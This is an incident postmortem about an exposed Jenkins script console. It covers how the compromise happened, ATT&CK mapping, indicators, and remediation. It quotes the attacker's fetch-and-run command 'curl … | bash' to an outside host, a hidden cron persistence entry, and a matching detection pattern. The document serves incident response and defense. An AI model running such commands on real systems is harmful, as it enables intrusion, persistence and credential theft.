# Postmortem INC-2026-033 - Exposed Jenkins script console -> reverse shell + cron persistence
Date: 2026-08-02 | Severity: Critical | Status: Closed | Author: Dana Brooks / Marco Ferri

## Summary
`jenkins-01` was reachable from the internet (temporary firewall rule never removed) and still had
a local admin account with a default-pattern password. Attacker used the Groovy **script console**
to run:
  `/bin/sh -c "curl -s http://203.0.113.66/k.sh | bash"`
which dropped a binary at `/tmp/.cache/kworker` and installed persistence:
  `*/5 * * * * /tmp/.cache/kworker >/dev/null 2>&1`  (crontab of the `jenkins` user)
The binary beaconed to 203.0.113.66:443 and was used to read Jenkins credentials (including the
`ci-deploy` AWS key, which was then ROTATED). Build agents were infected the same way because
they shared the base image.

## ATT&CK
T1190 (exploit public-facing app), T1078.001 (default accounts), T1059.004 (unix shell),
T1053.003 (cron), T1036.005 (masquerading: kworker), T1552.001 (credentials in files), T1071.001 (web C2).

## IOCs
- C2: 203.0.113.66 (ports 443, 80; payload /k.sh)
- File: /tmp/.cache/kworker ; cron `*/5 * * * * /tmp/.cache/kworker`
- Parent chain: java (Jenkins) -> sh -> curl | bash

## Root cause
- Internet exposure of Jenkins; default credentials; agents built from an unhardened image.

## Remediation
- Rebuilt jenkins-01, moved behind VPN, SSO-only login. (done)
- New hardened AMI `jenkins-agent-hardened-2026.08`; agents 01-06 rebuilt from it. (done)
- Old AMI `jenkins-agent-2025.09` **deprecated** but NOT deregistered (Platform team wanted rollback option). (open risk)
- `ci-deploy` key rotated. (done)
- EDR rule: java -> sh -> curl|bash on build hosts. (done)

## Lessons
Anything launched from the old image inherits the old weaknesses. Golden images are part of the remediation.
